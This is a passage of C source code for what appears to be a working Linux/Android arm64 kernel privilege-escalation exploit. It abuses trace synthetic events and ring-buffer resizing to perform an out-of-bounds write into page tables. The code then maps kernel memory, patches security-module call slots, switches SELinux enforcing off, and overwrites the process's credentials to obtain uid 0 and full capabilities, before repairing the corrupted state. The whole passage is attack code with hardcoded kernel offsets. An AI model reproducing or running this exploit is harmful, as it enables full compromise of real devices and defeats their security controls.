    if (write_append(SYNTH, "cc_s char[] s") != 0) { logmsg("ABORT cc_s"); cleanup(); return 3; }
    g_ccs_synth = 1;
    if (write_append(TRIG, "enable_event:synthetic:cc_s") != 0) { logmsg("ABORT ccs enable"); cleanup(); return 3; }
    g_ccs_enable = 1;
    fault_page();
    logmsg("cc_s ready");

    /* Phase 2: shrink + all-CPU spray + grow */
    if (write_plain(TR "/buffer_size_kb", "7") != 0) { logmsg("ABORT shrink"); cleanup(); return 5; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("shrink: buffer_size_kb=%s", cur);
        check(atoi(cur) == 7, "shrink_to_2_pages");
    }
    for (int c = 0; c < 8; c++) {
        pin_cpu(c);
        uint8_t *sb = spray_pte_pages(spray_n, "A");
        if (sb == NULL) { logmsg("ABORT spray cpu%d", c); cleanup(); return 5; }
        g_spray[c] = sb;
        g_spray_regions[c] = spray_n;
    }
    pin_cpu(g_tcpu);
    if (write_plain(TR "/buffer_size_kb", "11") != 0) { logmsg("ABORT grow"); cleanup(); return 5; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("grow: buffer_size_kb=%s", cur);
        check(atoi(cur) == 11, "grow_to_3_pages");
    }
    if (spray_b > 0) {
        pin_cpu(g_tcpu);
        uint8_t *sb = spray_pte_pages(spray_b, "B");
        if (sb) { g_spray_b = sb; g_spray_b_n = spray_b; }
    }

    /* Phase 3: verify neighbour (reads on read CPU) */
    pin_cpu(g_rcpu);
    uint64_t global_trace_rt = 0xffffffc0827a4f38ULL + g_slide;
    uint64_t p = 0, tr_buf = 0, buffers = 0, cpu_buf = 0;
    if (read_u64(global_trace_rt + 0x20, &p) != 0 || (p >> 48) != 0xffff) { logmsg("ABORT trace_buffer"); cleanup(); return 4; }
    tr_buf = p;
    if (read_u64(tr_buf + 0x48, &p) != 0) { logmsg("ABORT buffers"); cleanup(); return 4; }
    buffers = p;
    if (read_u64(buffers + (uint64_t)g_tcpu * 8, &p) != 0 || (p >> 48) != 0xffff) { logmsg("ABORT cpu_buffer"); cleanup(); return 4; }
    cpu_buf = p;
    /* dynamic slide/pa_base check via kimage_vaddr / kimage_voffset */
    {
        uint64_t kv = 0, ko = 0;
        uint64_t kv_addr = 0xffffffc081a77000ULL + g_slide;
        read_u64(kv_addr, &kv);
        read_u64(kv_addr + 8, &ko);
        logmsg("kimage_vaddr=0x%llx kimage_voffset=0x%llx", (unsigned long long)kv, (unsigned long long)ko);
        uint64_t slide2 = kv - 0xffffffc080000000ULL;
        uint64_t pab = kv - ko;
        logmsg("derived slide=0x%llx pa_base=0x%llx (args 0x%llx/0x%llx)",
               (unsigned long long)slide2, (unsigned long long)pab,
               (unsigned long long)g_slide, (unsigned long long)g_pa_base);
        check(slide2 == g_slide, "slide_matches");
        check(pab == g_pa_base, "pa_base_matches");
        if (slide2 != g_slide || pab != g_pa_base) { cleanup(); return 4; }
    }
    uint64_t nr_pages = 0;
    read_u64(cpu_buf + 0x28, &nr_pages);
    check(nr_pages == 3, "nr_pages_3");
    uint64_t bp[3] = {0, 0, 0}, pg[3] = {0, 0, 0};
    read_u64(cpu_buf + 0x38, &bp[0]);
    read_u64(bp[0] + 0x00, &bp[1]); bp[1] &= ~3ULL;
    read_u64(bp[1] + 0x00, &bp[2]); bp[2] &= ~3ULL;
    logmsg("bpages P=0x%llx Q=0x%llx N1=0x%llx", (unsigned long long)bp[0], (unsigned long long)bp[1], (unsigned long long)bp[2]);
    int good[3] = {0, 0, 0};
    for (int i = 0; i < 3; i++) {
        if (!bp[i] || (bp[i] >> 48) != 0xffff) continue;
        read_u64(bp[i] + 0x38, &pg[i]);
        int in_dm = (pg[i] >= 0xffffff8000000000ULL && pg[i] < 0xffffffc000000000ULL);
        if (!in_dm) continue;
        uint64_t nb = pg[i] + 4096;
        uint64_t q0 = 0, q1 = 0, q2 = 0, q3 = 0;
        int r0 = read_u64(nb, &q0), r1 = read_u64(nb + 8, &q1), r2 = read_u64(nb + 16, &q2), r3 = read_u64(nb + 24, &q3);
        good[i] = (r0 == 0 && r1 == 0 && r2 == 0 && r3 == 0 &&
                   q0 == PTE_ZERO && q1 == PTE_ZERO && q2 == 0 && q3 == 0);
        logmsg("bp[%d] page=0x%llx pfn=0x%llx neighbour pfn=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx good=%d",
               i, (unsigned long long)pg[i], (unsigned long long)((pg[i] - 0xffffff8000000000ULL) >> 12),
               (unsigned long long)((nb - 0xffffff8000000000ULL) >> 12),
               (unsigned long long)q0, (unsigned long long)q1, (unsigned long long)q2,
               (unsigned long long)q3, good[i]);
    }
    int target = -1;
    for (int i = 2; i >= 0; i--) if (good[i]) { target = i; break; }
    /* extra ownership checks on the candidate: PTE[15], PTE[64], PTE[511] must be 0 */
    if (target >= 0) {
        uint64_t nb = pg[target] + 4096;
        uint64_t e15 = 0, e64 = 0, e511 = 0;
        int a = read_u64(nb + 15*8, &e15), b2 = read_u64(nb + 64*8, &e64), c2 = read_u64(nb + 511*8, &e511);
        logmsg("extra PTE checks target=%d: e15=0x%llx(%d) e64=0x%llx(%d) e511=0x%llx(%d)",
               target, (unsigned long long)e15, a, (unsigned long long)e64, b2, (unsigned long long)e511, c2);
        if (!(a == 0 && e15 == 0 && b2 == 0 && e64 == 0 && c2 == 0 && e511 == 0)) {
            logmsg("extra PTE checks failed -> reject target");
            target = -1;
        }
    }
    g_pg[0] = pg[0]; g_pg[1] = pg[1]; g_pg[2] = pg[2];
    logmsg("VERIFY P=%d Q=%d N1=%d -> target_idx=%d", good[0], good[1], good[2], target);
    check(target >= 0, "target_neighbour_is_our_pte_page");
    if (target < 0) { cleanup(); logmsg("RESULT fail_count=%d", g_fail); return 1; }
    if (verify_only) { logmsg("verify_only: stopping before OOB"); cleanup(); logmsg("RESULT fail_count=%d", g_fail); return g_fail ? 1 : 0; }

    /* Phase 3b: locate our task_struct via the task list (backwards from tail) */
    uint64_t our_task = 0;
    {
        uint64_t init_task_rt = 0xffffffc0826ff240ULL + g_slide;
        logmsg("phase3b: task walk from init_task=0x%llx", (unsigned long long)init_task_rt);
        our_task = find_our_task(init_task_rt);
        logmsg("our_task=0x%llx", (unsigned long long)our_task);
        check(our_task != 0, "task_struct_found");
        if (our_task) {
            uint64_t tpid = 0;
            read_u64(our_task + 0x718, &tpid);
            logmsg("our_task.pid=%u (our tid=%d) %s", (unsigned)(tpid & 0xffffffff), g_pid,
                   (int)(tpid & 0xffffffff) == g_pid ? "MATCH" : "MISMATCH");
        }
    }

    /* Phase 4: exploit synth event cc769 + payload */
    ccs_hist_remove();
    pin_cpu(g_tcpu);
    snprintf(g_syn_name, sizeof(g_syn_name), "cc769");
    snprintf(g_syn_def, sizeof(g_syn_def), "cc769 long[] st");
    snprintf(g_action, sizeof(g_action), ".cc769($v)");
    if (write_append(SYNTH, g_syn_def) != 0) { logmsg("ABORT cc769"); cleanup(); return 6; }
    g_syn_created = 1;
    if (write_append(TRIG, "enable_event:synthetic:cc769") != 0) { logmsg("ABORT cc769 enable"); cleanup(); return 6; }
    g_syn_enable = 1;
    fault_page(); /* warm-up */
    logmsg("cc769 ready");

    uint64_t pa_k = g_pa_base + OFF_PA_K, pa_s = g_pa_base + OFF_PA_S, pa_z = g_pa_base + OFF_PA_Z;
    logmsg("PA_K=0x%llx PA_S=0x%llx PA_Z=0x%llx PTE_zero=0x%llx",
           (unsigned long long)pa_k, (unsigned long long)pa_s, (unsigned long long)pa_z,
           (unsigned long long)(pa_z | PTE_ZERO_FLAGS));
    uint64_t V[16], q[16];
    for (int k = 0; k < 16; k++) V[k] = 0;
    V[0] = pa_z | PTE_ZERO_FLAGS;
    for (int k = 1; k <= 14; k++) V[k] = (pa_k + (uint64_t)(k - 1) * 0x1000ULL) | PTE_FLAGS;
    V[15] = 0;
    pack_ptes(V, q);
    logmsg("payload q0=0x%llx q1=0x%llx q10=0x%llx q14=0x%llx q15=0x%llx",
           (unsigned long long)q[0], (unsigned long long)q[1], (unsigned long long)q[10],
           (unsigned long long)q[14], (unsigned long long)q[15]);

    /* Phase 5: OOB round 1 (escalation payload) */
    logmsg("phase5: OOB round 1 target=%d", target);
    int r1 = do_round(target, q, input_buf, "round1");
    if (r1 == -2) {
        logmsg("round1 ambiguous: trigger fired with extra events in window -> OOB may have happened; repairing now");
        check(0, "round1_oob_stats");
        int rp = run_repair(target, pg[target], pa_z, input_buf);
        check(rp == 0, "repair_after_ambiguous");
        if (rp != 0) { logmsg("REPAIR FAILED after ambiguous round - halting without exit"); for (;;) sleep(3600); }
        cleanup();
        logmsg("RESULT fail_count=%d", g_fail);
        return 8;
    }
    check(r1 == 0, "round1_oob_stats");
    if (r1 != 0) {
        logmsg("round1 failed before trigger (no OOB write happened); abort");
        cleanup();
        logmsg("RESULT fail_count=%d", g_fail);
        return 7;
    }

    /* Phase 6: find corrupted region */
    logmsg("phase6: scan regions for corrupted PTE page");
    uint8_t *region = NULL;
    for (int c = 0; c < 8 && !region; c++) {
        if (!g_spray[c]) continue;
        for (int i = 0; i < g_spray_regions[c]; i++) {
            uint8_t *r = g_spray[c] + (size_t)i * (2u << 20);
            uint64_t v = *(volatile uint64_t *)(r + 0x1000 + SLOT_CAPABLE_0);
            if ((v >> 48) == 0xffff) {
                region = r;
                logmsg("FOUND region cpu=%d idx=%d base=%p capable0=0x%llx", c, i, (void *)r, (unsigned long long)v);
                break;
            }
        }
    }
    if (!region && g_spray_b) {
        for (int i = 0; i < g_spray_b_n; i++) {
            uint8_t *r = g_spray_b + (size_t)i * (2u << 20);
            uint64_t v = *(volatile uint64_t *)(r + 0x1000 + SLOT_CAPABLE_0);
            if ((v >> 48) == 0xffff) {
                region = r;
                logmsg("FOUND region sprayB idx=%d base=%p capable0=0x%llx", i, (void *)r, (unsigned long long)v);
                break;
            }
        }
    }
    check(region != NULL, "region_found");
    if (!region) {
        logmsg("region not found (neighbour PTE page not ours?); repair only");
        goto repair;
    }
    /* verify slots */
    {
        uint8_t *k = region + 0x1000;
        /* restore inactive syslog_2/3/4 static_call slots (0xa98..0xadf) to
         * their original zero state (they were clobbered by a stale-TLB write
         * in an earlier run) */
        for (int off = 0xa98; off < 0xae0; off += 8)
            *(volatile uint64_t *)(k + off) = 0;
        __sync_synchronize();
        logmsg("syslog_2..4 slots zeroed");
        uint64_t exp_c0 = LK_CAP_CAPABLE + g_slide, exp_c1 = LK_SAFESETID_CAPABLE + g_slide;
        uint64_t exp_c2 = LK_SELINUX_CAPABLE + g_slide, exp_c3 = LK_BPF_LSM_CAPABLE + g_slide;
        uint64_t exp_s0 = LK_CAP_CAPSET + g_slide, exp_s1 = LK_SELINUX_CAPSET + g_slide;
        uint64_t exp_s2 = LK_BPF_LSM_CAPSET + g_slide;
        uint64_t o_c0 = *(volatile uint64_t *)(k + SLOT_CAPABLE_0);
        uint64_t o_c1 = *(volatile uint64_t *)(k + SLOT_CAPABLE_1);
        uint64_t o_c2 = *(volatile uint64_t *)(k + SLOT_CAPABLE_2);
        uint64_t o_c3 = *(volatile uint64_t *)(k + SLOT_CAPABLE_3);
        uint64_t o_s0 = *(volatile uint64_t *)(k + SLOT_CAPSET_0);
        uint64_t o_s1 = *(volatile uint64_t *)(k + SLOT_CAPSET_1);
        uint64_t o_s2 = *(volatile uint64_t *)(k + SLOT_CAPSET_2);
        uint32_t a_c0 = *(volatile uint32_t *)(k + SLOT_CAPABLE_0 + 8);
        uint32_t a_c1 = *(volatile uint32_t *)(k + SLOT_CAPABLE_1 + 8);
        uint32_t a_c2 = *(volatile uint32_t *)(k + SLOT_CAPABLE_2 + 8);
        uint32_t a_c3 = *(volatile uint32_t *)(k + SLOT_CAPABLE_3 + 8);
        uint32_t a_s0 = *(volatile uint32_t *)(k + SLOT_CAPSET_0 + 8);
        uint32_t a_s1 = *(volatile uint32_t *)(k + SLOT_CAPSET_1 + 8);
        uint32_t a_s2 = *(volatile uint32_t *)(k + SLOT_CAPSET_2 + 8);
        uint8_t enf = *(volatile uint8_t *)(region + 0xa000 + OFF_ENFORCING);
        logmsg("slots: c0=0x%llx c1=0x%llx c2=0x%llx c3=0x%llx s0=0x%llx s1=0x%llx s2=0x%llx",
               (unsigned long long)o_c0, (unsigned long long)o_c1, (unsigned long long)o_c2,
               (unsigned long long)o_c3, (unsigned long long)o_s0, (unsigned long long)o_s1,
               (unsigned long long)o_s2);
        logmsg("active: %u %u %u %u | %u %u %u ; enforcing=%u",
               a_c0, a_c1, a_c2, a_c3, a_s0, a_s1, a_s2, enf);
        int slots_ok = (o_c0 == exp_c0 && o_c1 == exp_c1 && o_c2 == exp_c2 && o_c3 == exp_c3 &&
                        o_s0 == exp_s0 && o_s1 == exp_s1 && o_s2 == exp_s2 &&
                        a_c0 == 1 && a_c1 == 1 && a_c2 == 1 && a_c3 == 1 &&
                        a_s0 == 1 && a_s1 == 1 && a_s2 == 1 && enf == 1);
        check(slots_ok, "static_call_slots_match_expected");
        if (!slots_ok) {
            logmsg("slot verification failed -> repair and abort");
            goto repair;
        }
        /* escalate */
        logmsg("phase7: patch keys + enforcing, capset, setresuid(0)");
        *(volatile uint64_t *)(k + SLOT_CAPABLE_0) = o_c3;
        *(volatile uint64_t *)(k + SLOT_CAPABLE_1) = o_c3;
        *(volatile uint64_t *)(k + SLOT_CAPABLE_2) = o_c3;
        *(volatile uint64_t *)(k + SLOT_CAPSET_0) = o_s2;
        *(volatile uint64_t *)(k + SLOT_CAPSET_1) = o_s2;
        *(volatile uint64_t *)(k + SLOT_CAPSET_2) = o_s2;
        __sync_synchronize();
        *(volatile uint8_t *)(region + 0xa000 + OFF_ENFORCING) = 0;
        __sync_synchronize();
        struct { uint32_t version; int pid; } hdr = { 0x20080522, 0 };
        struct { uint32_t effective, permitted, inheritable; } data[2];
        data[0].effective = data[0].permitted = data[0].inheritable = 0xffffffffu;
        data[1].effective = data[1].permitted = data[1].inheritable = 0x1ffu;
        long cr = syscall(SYS_capset, &hdr, data);
        logmsg("capset rc=%ld errno=%d", cr, errno);
        int sr = setresuid(0, 0, 0);
        logmsg("setresuid(0,0,0) rc=%d errno=%d uid=%d euid=%d", sr, errno, (int)getuid(), (int)geteuid());
        check(getuid() == 0 && geteuid() == 0, "uid_is_0");
        if (getenv("KSU_GATE")) {
            int kgf = ksu_gate_tests(g_slide, "L1", (volatile uint8_t *)(region + 0xa000 + OFF_ENFORCING));
            check(kgf == 0, "ksu_gate_all");
        }
        uint64_t capeff = read_cap_field("CapEff");
        logmsg("CapEff after capset/setresuid=0x%llx (cap_capset replaced -> no cred assignment; full caps via cred write below)",
               (unsigned long long)capeff);
        /* restore keys immediately */
        *(volatile uint64_t *)(k + SLOT_CAPABLE_0) = o_c0;
        *(volatile uint64_t *)(k + SLOT_CAPABLE_1) = o_c1;
        *(volatile uint64_t *)(k + SLOT_CAPABLE_2) = o_c2;
        *(volatile uint64_t *)(k + SLOT_CAPSET_0) = o_s0;
        *(volatile uint64_t *)(k + SLOT_CAPSET_1) = o_s1;
        __sync_synchronize();
        int restored = (*(volatile uint64_t *)(k + SLOT_CAPABLE_0) == o_c0 &&
                        *(volatile uint64_t *)(k + SLOT_CAPABLE_1) == o_c1 &&
                        *(volatile uint64_t *)(k + SLOT_CAPABLE_2) == o_c2 &&
                        *(volatile uint64_t *)(k + SLOT_CAPSET_0) == o_s0 &&
                        *(volatile uint64_t *)(k + SLOT_CAPSET_1) == o_s1 &&
                        *(volatile uint64_t *)(k + SLOT_CAPSET_2) == o_s2);
        check(restored, "static_call_keys_restored");
        /* permissive root action: truncate error_log */
        {
            int efd = open(TR "/error_log", O_WRONLY | O_TRUNC);
            if (efd >= 0) close(efd);
            logmsg("error_log truncate fd=%d errno=%d", efd, errno);
        }
        /* restore enforcing=1 */
        *(volatile uint8_t *)(region + 0xa000 + OFF_ENFORCING) = 1;
        __sync_synchronize();
        check(*(volatile uint8_t *)(region + 0xa000 + OFF_ENFORCING) == 1, "enforcing_restored_1");
    }
    /* Phase 7b: cred write for full CapEff (requires our task_struct) */
    if (our_task) {
        pin_cpu(g_rcpu);
        uint64_t cred = 0;
        int cr = read_u64(our_task + 0x908, &cred);
        ccs_hist_remove();
        logmsg("task->cred read=%d -> 0x%llx", cr, (unsigned long long)cred);
        if (cr == 0 && (cred >> 48) == 0xffff) {
            uint64_t c8 = 0, c24 = 0;
            read_u64(cred + 8, &c8);
            read_u64(cred + 24, &c24);
            logmsg("cred sanity via 99163: cred+8=0x%llx (uid=%u gid=%u) cred+24=0x%llx (euid=%u egid=%u)",
                   (unsigned long long)c8, (unsigned)(c8 & 0xffffffff), (unsigned)(c8 >> 32),
                   (unsigned long long)c24, (unsigned)(c24 & 0xffffffff), (unsigned)(c24 >> 32));
            ccs_hist_remove();
        }
        /* Flush stale TLB entries for the region: round-1 accesses to
         * PTE[1] (and PTE[10]) can leave prefetched TLB entries for other
         * PTEs in the same 64-byte PTE cache lines (observed: round-2 read
         * through PTE[3] returned the old round-1 PA_K+0x2000 mapping).
         * At this point PTE[1..14] still hold the round-1 PA_K mappings
         * (non-special), so mprotect(PROT_NONE)->mprotect(PROT_READ|WRITE)
         * is safe: pte_modify only rewrites the protection bits to
         * PAGE_READONLY (PTE_WRITE/DBM cleared, RDONLY set) and flushes the
         * range TLB.  Round 2 then overwrites PTE[0..14] with fresh PTEs
         * (PTE[3] = cred page with PTE_FLAGS incl. DBM), so the first
         * access after round 2 walks the new PTE. */
        {
            int f1 = mprotect(region, 2u << 20, PROT_NONE);
            int f2 = mprotect(region, 2u << 20, PROT_READ | PROT_WRITE);
            logmsg("pre-round2 TLB flush: mprotect(PROT_NONE)=%d mprotect(PROT_READ|WRITE)=%d errno=%d",
                   f1, f2, errno);
            check(f1 == 0 && f2 == 0, "pre_round2_tlb_flush");
        }
        if (cr == 0 && (cred >> 48) == 0xffff) {
            uint64_t pa_cred = cred - 0xffffff8000000000ULL;
            uint64_t cred_page = pa_cred & ~0xfffULL;
            uint64_t cred_off = pa_cred & 0xfffULL;
            logmsg("cred pa=0x%llx page=0x%llx off=0x%llx", (unsigned long long)pa_cred,
                   (unsigned long long)cred_page, (unsigned long long)cred_off);
            if (cred_page < 0x1000000000ULL && cred_off + 0x60 <= 4096) {
                uint64_t Vc[16], qc[16];
                for (int i = 0; i < 16; i++) Vc[i] = 0;
                Vc[0] = pa_z | PTE_ZERO_FLAGS;
                Vc[1] = pa_z | PTE_ZERO_FLAGS;
                Vc[3] = cred_page | PTE_FLAGS;   /* never-accessed VA page 3: no stale TLB */
                for (int i = 4; i <= 14; i++) Vc[i] = pa_z | PTE_ZERO_FLAGS;
                Vc[15] = 0;
                pack_ptes(Vc, qc);
                pin_cpu(g_tcpu);
                int r2 = do_round(target, qc, input_buf, "round2_cred");
                check(r2 == 0, "round2_cred_oob_stats");
                if (r2 == 0 && region) {
                    uint8_t *cb = region + 0x3000 + cred_off;
                    uint32_t cu0 = *(volatile uint32_t *)(cb + 8);
                    uint32_t ce0 = *(volatile uint32_t *)(cb + 24);
                    logmsg("cred before: uid=%u euid=%u", cu0, ce0);
                    *(volatile uint32_t *)(cb + 12) = 0;
                    *(volatile uint32_t *)(cb + 20) = 0;
                    *(volatile uint32_t *)(cb + 28) = 0;
                    *(volatile uint32_t *)(cb + 36) = 0;
                    *(volatile uint64_t *)(cb + 48) = 0x1ffffffffffULL;
                    *(volatile uint64_t *)(cb + 56) = 0x1ffffffffffULL;
                    *(volatile uint64_t *)(cb + 64) = 0x1ffffffffffULL;
                    *(volatile uint64_t *)(cb + 72) = 0x1ffffffffffULL;
                    *(volatile uint64_t *)(cb + 80) = 0;
                    __sync_synchronize();
                    uint64_t ce = read_cap_field("CapEff");
                    uint64_t cp = read_cap_field("CapPrm");
                    uint64_t ci = read_cap_field("CapInh");
                    uint64_t cbnd = read_cap_field("CapBnd");
                    logmsg("after cred write: CapEff=0x%llx CapPrm=0x%llx CapInh=0x%llx CapBnd=0x%llx uid=%d gid=%d",
                           (unsigned long long)ce, (unsigned long long)cp, (unsigned long long)ci,
                           (unsigned long long)cbnd, (int)getuid(), (int)getgid());
                    check(ce == 0x1ffffffffffULL && cp == 0x1ffffffffffULL &&
                          cbnd == 0x1ffffffffffULL && ci == 0x1ffffffffffULL, "cap_full_via_cred_write");
                }
            } else {
                logmsg("cred page/off out of range, skip cred write");
            }
        }
    }

repair:
    /* Phase 8: repair round: PTE[0..14] = PTE_zero */
    logmsg("phase8: repair round target=%d", target);
    {
        int rr = run_repair(target, pg[target], pa_z, input_buf);
        check(rr == 0, "repair_round_ok");
        if (rr != 0) {
            logmsg("REPAIR FAILED - halting without exit to avoid panic");
            for (;;) sleep(3600);
        }
    }
    if (region) {
        logmsg("phase9: TLB flush + verify");
        int mp1 = mprotect(region, 2u << 20, PROT_NONE);
        int mp2 = mprotect(region, 2u << 20, PROT_READ);
        logmsg("mprotect rc=%d/%d errno=%d", mp1, mp2, errno);
        volatile uint64_t v0 = *(volatile uint64_t *)(region + 0x0000);
        volatile uint64_t v1 = *(volatile uint64_t *)(region + 0x1000);
        volatile uint64_t v2 = *(volatile uint64_t *)(region + 0xa000 + OFF_ENFORCING);
        logmsg("post-repair reads: r0=0x%llx r1=0x%llx rS=0x%llx", (unsigned long long)v0,
               (unsigned long long)v1, (unsigned long long)v2);
        check(v0 == 0 && v1 == 0 && v2 == 0, "post_repair_reads_zero");
    }
    cleanup();
    logmsg("RESULT fail_count=%d", g_fail);
    return g_fail ? 1 : 0;
}
